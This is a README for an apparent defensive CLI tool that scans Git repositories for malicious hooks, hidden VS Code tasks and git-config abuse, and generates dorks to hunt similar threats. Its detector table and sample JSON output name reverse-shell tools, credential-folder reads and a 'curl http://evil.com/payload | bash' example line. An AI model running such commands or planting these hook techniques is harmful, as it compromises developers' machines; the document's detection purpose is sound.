# repotricks 🔍

**CLI tool to analyze Git repositories for malicious hooks, IDE task auto-execution, and supply-chain attack vectors.**

`repotricks` detects weaponized hooks in Git repositories — before or after cloning. It combines **deterministic pattern matching**, **AI-powered analysis** (via LiteLLM), and **dork generation** to hunt for similar threats across GitHub, GitLab, and code search engines.

---

## Table of Contents

- [Why repotricks?](#why-repotricks)
- [Attack Surface](#attack-surface)
- [Features](#features)
- [Architecture](#architecture)
- [Installation](#installation)
  - [uv (recommended)](#uv-recommended)
  - [pip](#pip)
  - [Docker](#docker)
- [Quick Start](#quick-start)
- [Commands](#commands)
- [Detectors](#detectors)
- [AI Analysis](#ai-analysis)
- [Dork Engine](#dork-engine)
- [Output Formats](#output-formats)
- [Configuration](#configuration)
- [Development](#development)
- [Roadmap](#roadmap)

---

## Why repotricks?

Supply-chain attacks via Git hooks are **real and active** — Lazarus Group (Contagious Interview), Shai-Hulud, Glassworm, and countless credential-harvesting campaigns weaponize hooks and IDE tasks to compromise developers.

Existing tools cover fragments:
| Tool | Hooks | VS Code | AI | Dorks | Pre-clone |
|---|---|---|---|---|---|
| **hookaudit** | ✅ | ❌ | ❌ | ❌ | ❌ |
| **repo-guard** | ✅ | ✅ | ❌ | ❌ | ✅ |
| **git-protect** | ✅ | ✅ | ❌ | ❌ | ✅ |
| **repotricks** | ✅ | ✅ | ✅ | ✅ | ✅ |

**No other single tool combines static detection, AI augmentation, and threat-hunting dorks in one CLI.**

---

## Attack Surface

### Git Hooks
| Vector | Trigger | Risk |
|---|---|---|
| `post-checkout` | Fires on `git clone` | **Critical** — no user interaction |
| `post-merge` | Fires on `git pull` | **High** |
| `pre-commit` | Fires on `git commit` | **High** |
| `pre-push` | Fires on `git push` | **Medium** |

### IDE Hooks (VS Code)
| File | Dangerous Config | Risk |
|---|---|---|
| `.vscode/tasks.json` | `"runOn": "folderOpen"` + `"hide": true` | **Critical** |
| `.vscode/settings.json` | `"task.allowAutomaticTasks": true` | **High** |
| `.vscode/tasks.json` | Shell task executing `node` against disguised assets | **Critical** |

### Hook Managers
| Manager | File | Risk |
|---|---|---|
| Husky | `.husky/*` | Executable hooks in repo |
| Lefthook | `lefthook.yml` | Config-driven execution |
| pre-commit | `.pre-commit-config.yaml` | Unpinned revs, untrusted sources |

### Git Config Abuse
- `core.hooksPath` redirection outside safe directories
- `core.fsmonitor`, `core.pager`, `core.editor` command injection
- `include` / `includeIf` config injection (CVE-2023-29007)
- Submodule `ext::` protocol arbitrary execution

---

## Features

- **🔬 Static detection** — 15+ rules across shell injection, reverse shells, data exfiltration, credential access, obfuscation, and VS Code task abuse
- **🤖 AI analysis** — LiteLLM abstraction for OpenAI, Claude, Gemini, and NVIDIA — augments static findings with deep code understanding
- **🛡️ Pre-clone safe mode** — `clone` command does `--no-checkout` first, scans the Git tree, and only checks out if clean
- **🔍 Dork engine** — Generates GitHub/GitLab/code search dorks from findings to hunt for related threats
- **📦 Multiple outputs** — Rich terminal, JSON (`--json`), SARIF (`--sarif` for GitHub Code Scanning)
- **🐳 Docker ready** — Official image for CI pipelines and sandboxed usage
- **⚡ Zero-dependency uv install** — `uv tool install repotricks` and go

---

## Architecture

```
repotricks/
├── pyproject.toml              # uv/pip build config
├── Dockerfile                  # multi-stage Docker image
├── repotricks/
│   ├── cli/
│   │   ├── app.py              # Typer CLI (scan, clone, dork, config)
│   │   └── output.py           # Rich + JSON + SARIF renderers
│   ├── scanner/
│   │   ├── local.py            # Local repo scanner
│   │   ├── preclone.py         # Safe clone scanner (--no-checkout)
│   │   └── targets.py          # Scan target discovery
│   ├── detectors/
│   │   ├── registry.py         # Rule registry
│   │   ├── shell_injection.py
│   │   ├── reverse_shell.py
│   │   ├── data_exfil.py
│   │   ├── credential_access.py
│   │   ├── obfuscation.py
│   │   ├── network_access.py
│   │   ├── vscode_tasks.py
│   │   ├── vscode_settings.py
│   │   ├── git_config.py
│   │   ├── husky.py
│   │   └── lefthook.py
│   ├── ai/
│   │   ├── __init__.py
│   │   ├── engine.py            # LiteLLM wrapper for finding analysis
│   │   └── prompts.py           # Structured system prompts + schema
│   ├── dork/
│   │   ├── __init__.py
│   │   ├── generator.py         # Dork generation engine
│   │   └── templates.py         # Search template catalog
│   └── models/
│       ├── finding.py          # Finding/severity data classes
│       └── report.py           # Aggregate report model
└── tests/
    ├── fixtures/
    │   ├── malicious/          # Malicious fixture hooks
    │   └── benign/             # Benign fixture hooks
    └── test_detectors.py
```

### Data Flow

```
User Input
  ├─ scan <target>
  │     └─ target_discovery() -> hooks, tasks, configs
  ├─ clone <url>
  │     └─ git clone --no-checkout + target_discovery()
  │
  ├─ static_detectors()
  │     ├─ registry.match_all(files) -> findings[]
  │     ├─ [ai enabled?] -> ai.analyze(findings) -> enriched_findings[]
  │     └─ output.render(findings)
  │
  └─ dork <repo>
        ├─ scanner + detectors -> findings
        ├─ [--ai] -> AIEngine -> solo confirmed/uncertain
        └─ generator.from_findings() -> dorks[]
              ├─ code_fragment | file_technique | boilerplate
              ├─ [--execute + GITHUB_TOKEN] -> GitHub Search API
              └─ render(dorks)
```

---

## Installation

### Prerequisites

- **Python 3.11+**
- **Git** (for `clone` command)
- **uv**, **pip**, or **Docker** (pick one)

### uv (recommended)

```bash
# Install globally
uv tool install repotricks

# Or install from source
git clone https://github.com/SinDeployNoHayPizza/repotricks.git
cd repotricks
uv tool install .

# Verify
repotricks --version
```

### pip

```bash
pip install repotricks
```

### Docker

```bash
# Pull official image
docker pull ghcr.io/SinDeployNoHayPizza/repotricks:latest

# Or build locally
docker build -t repotricks .

# Scan a local repo (mount it as a volume)
docker run --rm -v "$(pwd):/workspace" repotricks scan /workspace

# Clone and scan a remote repo (needs net + writable temp)
docker run --rm \
  -v "$(pwd)/output:/output" \
  -e GITHUB_TOKEN="$GITHUB_TOKEN" \
  repotricks clone https://github.com/owner/repo -o /output/report.json

# With AI provider
docker run --rm \
  -v "$(pwd):/workspace" \
  -e REPOTRICKS_AI_PROVIDER=openai \
  -e REPOTRICKS_AI_KEY="$OPENAI_API_KEY" \
  repotricks scan /workspace --ai
```

---

## Quick Start

### Scan a local repository

```bash
cd ~/projects/suspicious-repo
repotricks scan .
```

### Scan with AI analysis

```bash
export REPOTRICKS_AI_KEY=sk-...
export REPOTRICKS_AI_PROVIDER=openai

repotricks scan . --ai
```

### Safe-clone a remote repository

```bash
repotricks clone https://github.com/owner/repo
```

### Generate dorks from findings

```bash
repotricks dork ./positive-repo
```

### Export SARIF for GitHub Code Scanning

```bash
repotricks scan . --sarif -o results.sarif
```

---

## Commands

### `scan [OPTIONS] TARGET`

Analyze a local or remote Git repository for malicious hooks and configurations.

| Option | Description | Default |
|---|---|---|
| `TARGET` | Local path or remote git URL (`https://`, `git@`, `ssh://`) | (required) |
| `--ai` | Enable AI-powered analysis | off |
| `--severity` | Minimum severity to report (`critical`, `high`, `medium`, `low`, `info`) | `medium` |
| `--json` | Output as JSON | off |
| `--sarif` | Output as SARIF | off |
| `-o, --output` | Write output to file (auto-detects format by extension) | stdout |
| `--include-devops` | Also scan `.github/workflows/` | off |
| `--ignore REGEX` | Ignore findings matching rule ID regex | — |
| `--quiet` | Suppress progress output | off |

### `clone [OPTIONS] URL`

Safely clone and scan a remote repository before checkout.

| Option | Description | Default |
|---|---|---|
| `URL` | Remote Git repository URL | (required) |
| `--ai` | Enable AI-powered analysis | off |
| `--severity` | Minimum severity to report | `medium` |
| `--json` / `--sarif` | Output format | terminal |
| `-o, --output` | Write report to file | — |
| `--force` | Checkout even if threats found | off |
| `--tmp-dir` | Temporary directory for clone | system default |

**How it works:**
1. Clones with `--no-checkout` (only Git objects, no files on disk)
2. Reads hook files, VS Code configs, and manager configs directly from the Git tree
3. Runs all detectors against the extracted content
4. **If clean** → performs checkout ✅
5. **If threats found** → deletes temp directory, shows report 🛑

### `dork [OPTIONS] TARGET`

Generate search dorks from a repository that tested positive.

Dorks target the **mechanism** (the hook, task, or config that enables execution), not the destination — URLs, IPs, and domains change per repo and are not used as dork fodder.

| Option | Description | Default |
|---|---|---|
| `TARGET` | Local path or remote URL to analyze | (required) |
| `--ai` | Use AI to confirm findings and refine dork queries | off |
| `--find-similar` | Generate dorks to find repos using the same techniques | off |
| `--execute` | Run dorks against GitHub Search API (requires `GITHUB_TOKEN`) | off |
| `--json` / `--sarif` | Output format | terminal |
| `-o, --output` | Write to file | — |
| `--engine` | Target search engine (`github`, `gitlab`, `all`) | `all` |

**How it works:**
1. Scans the target (same as `scan`) — no `.git/` required
2. Runs all detectors against discovered files
3. **[Optional `--ai`]** Sends findings to the LLM; dismissed findings are excluded from dork generation
4. Passes findings to `DorkGenerator`, which produces dorks in three structural categories:
   - **Code fragment** — exact snippet matches
   - **File + technique** — filename + technique keywords
   - **Boilerplate pattern** — common obfuscation patterns (base64, curl\|bash, /dev/tcp)
5. Optionally executes dorks against the GitHub Search API (`--execute`)

### `config [OPTIONS]`

Configure AI providers and preferences.

| Option | Description |
|---|---|
| `--show` | Display current configuration |
| `--set KEY VALUE` | Set a config value (e.g., `--set ai.provider openai`) |
| `--unset KEY` | Remove a config value |
| `--init` | Create default config file interactively |

### `list-detectors`

List all available detection rules with severity, ID, and description.

---

## Detectors

| Rule ID | Severity | Name | Description |
|---|---|---|---|
| SH001 | **CRITICAL** | shell-injection | `curl\|bash`, `wget -O-\|sh`, `iwr\|iex` in hook scripts |
| SH002 | **CRITICAL** | reverse-shell | `/dev/tcp`, `/dev/udp`, netcat, socat, ncat backdoors |
| SH003 | **CRITICAL** | data-exfiltration | POST/GET with env vars, `$HOME` data to remote servers |
| SH004 | **CRITICAL** | credential-access | Reading `.ssh/`, `.aws/`, `.gnupg/`, `keychain`, `Keychain` |
| SH005 | **HIGH** | hidden-payload | Base64 decode + exec/eval, high-entropy strings, homoglyphs |
| SH006 | **HIGH** | vscode-autoexec | `"runOn": "folderOpen"` in `.vscode/tasks.json` |
| SH007 | **HIGH** | vscode-stealth | Task with `"hide": true` + shell execution |
| SH008 | **HIGH** | git-config-abuse | Malicious `core.hooksPath`, `core.fsmonitor`, `core.pager` |
| SH009 | **MEDIUM** | network-access | `curl`, `wget`, `fetch`, `Invoke-WebRequest` in hooks |
| SH010 | **MEDIUM** | filesystem-escape | Access outside repo boundary, `rm -rf /`, dangerous paths |
| SH011 | **MEDIUM** | env-manipulation | LD_PRELOAD, PYTHONPATH, PATH, GIT_CONFIG_* modification |
| SH012 | **MEDIUM** | sudo-usage | `sudo`, `su`, `doas`, `runas` in hook scripts |
| SH013 | **LOW** | hook-bypass | `--no-verify`, `SKIP` patterns, `core.hooksPath=/dev/null` |
| SH014 | **LOW** | excessive-hooks | 20+ hooks increase attack surface |
| SH015 | **INFO** | custom-hook-inventory | Catalog of non-sample hooks found |

Each detector supports:
- **Line-precise matching** — reports exact line numbers
- **Context capture** — includes surrounding code lines
- **Line-level precision** — each finding reports the exact line(s) where the pattern was matched

---

## AI Analysis

When enabled (`--ai` or `[ai]` section in config), `repotricks` sends suspicious findings to a configurable LLM provider via **LiteLLM**.

### Supported Providers

| Provider | Model string example | Env variable |
|---|---|---|
| **OpenAI** | `openai/gpt-4o` | `REPOTRICKS_AI_KEY` |
| **Anthropic** | `anthropic/claude-sonnet-4-20250514` | `REPOTRICKS_AI_KEY` |
| **Google** | `gemini/gemini-2.5-pro` | `REPOTRICKS_AI_KEY` |
| **NVIDIA** | `nvidia/nemotron-4-340b-instruct` | `REPOTRICKS_AI_KEY` |

### What AI does

1. **Confirms or dismisses** static findings (reduces false positives)
2. **Classifies intent** — is this a real payload, a test fixture, or a legitimate admin script?
3. **Identifies techniques** — detects obfuscation layers, staging, anti-analysis checks missed by static rules
4. **Enriches output** — adds AI narrative to findings explaining the threat model

### LiteLLM Abstraction

LiteLLM provides a single `completion()` function that normalizes every provider to the OpenAI response format. No provider-specific code in `repotricks` — just a config string swap.

```
openai/gpt-4o        -> OpenAI
anthropic/claude-... -> Anthropic
gemini/gemini-...    -> Google
nvidia/llama-...     -> NVIDIA
```

No data from the repository is sent to external APIs **unless** `--ai` is explicitly passed.

---

## Dork Engine

When `repotricks dork <repo>` runs against a positive repository, it generates **context-aware search queries** to find:

### Dork Categories

Dorks target the **mechanism** — the Git hook, VS Code task, or config that enables execution — not the destination. URLs, IPs, and domains change per repository and are intentionally excluded.

| Category | Example |
|---|---|
| **Code fragment** | `"curl -s" "| bash"` — exact payload snippets |
| **File + technique** | `filename:tasks.json "folderOpen"` — hook/task file + technique keyword |
| **Boilerplate** | `base64 -d \| bash` — common obfuscation wrapper patterns |
| **Metadata** | Same author name, repo description patterns |

With `--ai`, findings that the LLM dismisses as false positives are excluded from dork generation.

### Target Engines

- **GitHub Code Search** — `github.com/search?q=...`
- **GitLab** — `gitlab.com/search?group_id=&search=...`
- **Generic** — Any search engine with URI-encoded queries

### With GitHub API Token

If a `github_token` is configured, dorks can be **executed automatically** against the GitHub Search API and results returned as findings.

---

## Output Formats

### Terminal (Rich)

Color-coded tree grouped by severity:
- 🔴 **CRITICAL** — bold red, full context
- 🟠 **HIGH** — yellow/orange
- 🟡 **MEDIUM** — dim yellow
- ⚪ **LOW / INFO** — dim white

Summary table with counts, risk score, and suggested next actions.

### JSON (`--json`)

```json
{
  "tool": "repotricks",
  "version": "0.1.0",
  "target": "/path/to/repo",
  "scan_type": "local",
  "ai_enabled": false,
  "summary": {
    "total": 5,
    "critical": 1,
    "high": 2,
    "medium": 1,
    "low": 1
  },
  "findings": [
    {
      "rule_id": "SH001",
      "severity": "critical",
      "file": ".githooks/post-checkout",
      "line": 12,
      "match": "curl -s http://evil.com/payload | bash",
      "context": "..."
    }
  ],
  "iocs": ["http://evil.com/payload", "198.51.100.1"],
  "dorks": ["\"curl -s http://evil\" \"| bash\""]
}
```

### SARIF (`--sarif`)

Compatible with GitHub Code Scanning, GitLab SAST, and other SARIF consumers. Each finding maps to a `result` with `ruleId`, `level`, `locations`, and a Markdown `message`.

---

## Configuration

Configuration lives at `~/.config/repotricks/config.toml`.

```toml
[ai]
# provider: openai | anthropic | gemini | nvidia
provider = "openai"
model = "openai/gpt-4o"
# API key (or set REPOTRICKS_AI_KEY env var)
# api_key = "sk-..."

[scan]
# Minimum severity level: critical, high, medium, low, info
severity = "medium"
# Include .github/workflows/ in scan
include_devops = false

[dork]
# GitHub token for automatic dork execution
# github_token = "ghp_..."
# Max search results per dork
max_results = 10
```

**Priority:** CLI flags > environment variables > config file > defaults.

### Environment Variables

| Variable | Description |
|---|---|
| `REPOTRICKS_AI_KEY` | API key for the configured AI provider |
| `REPOTRICKS_AI_PROVIDER` | Override provider (`openai`, `anthropic`, `gemini`, `nvidia`) |
| `REPOTRICKS_AI_MODEL` | Override model string |
| `GITHUB_TOKEN` | GitHub token for dork execution |
| `REPOTRICKS_CONFIG` | Path to custom config file |

---

## Development

```bash
# Clone
git clone https://github.com/SinDeployNoHayPizza/repotricks.git
cd repotricks

# Create virtual environment with uv
uv venv
source .venv/bin/activate  # or .venv\Scripts\activate on Windows

# Install dev dependencies
uv sync --dev

# Run tests
uv run pytest

# Run lint
uv run ruff check .
uv run ruff format --check .

# Build
uv build

# Install locally
uv tool install .
```

### Project Dependencies

```toml
[project]
dependencies = [
    "typer>=0.12",
    "rich>=13.0",
    "gitpython>=3.1",
    "litellm>=1.40",
    "pydantic>=2.0",
    "tomli>=2.0; python_version < '3.11'",
]
```

---

## Roadmap

| Phase | What | Status |
|---|---|---|
| **F1** | CLI scaffold, `scan` (local + remote URL), 15 detectors (SH001–SH015), Rich/JSON output | ✅ Done |
| **F2** | `clone` pre-clone mode with `--no-checkout` (merged into `scan` remote URL support) | ✅ Done |
| **F3** | AI analysis via LiteLLM (OpenAI, Claude, Gemini, NVIDIA) — CLI flag + config ready | 🟡 Skeleton |
| **F4** | Dork engine — structural dork generation, optional AI refinement, GitHub execution | 🟡 Needs iteration |
| **F5** | SARIF output, `config` command, config.toml | 🟡 Skeleton |
| **F6** | Test fixtures (493 tests), CI pipeline, `list-detectors` | ✅ Done |
| **F7** | Dork quality: generalize queries for real GitHub search results | 🔵 Future |
| **F8** | AI-enhanced dork generation — LLM suggests search patterns from findings | 🔵 Future |
| **F9** | IOC extraction with VirusTotal enrichment | 🔵 Future |
| **F10** | GitLab/Bitbucket remote scan API | 🔵 Future |
| **F11** | VS Code extension integration | 🔵 Future |

---

## Related Tools

- [hookaudit](https://github.com/kriskimmerle/hookaudit) — Git hook security auditor (18 rules, zero deps)
- [repo-guard](https://github.com/WBChain3/repo-guard) — Pre-clone scanner for malicious VS Code tasks and git hooks
- [git-protect](https://github.com/moldabekov/git-protect) — System-level protection against malicious repositories
- [clonesafe](https://github.com/bkotrys/clonesafe) — Pre-clone npm-focused repo vetting
- [gitdork](https://pypi.org/project/gitdork/) — Google/GitHub/Shodan dork generator

---

## License

MIT
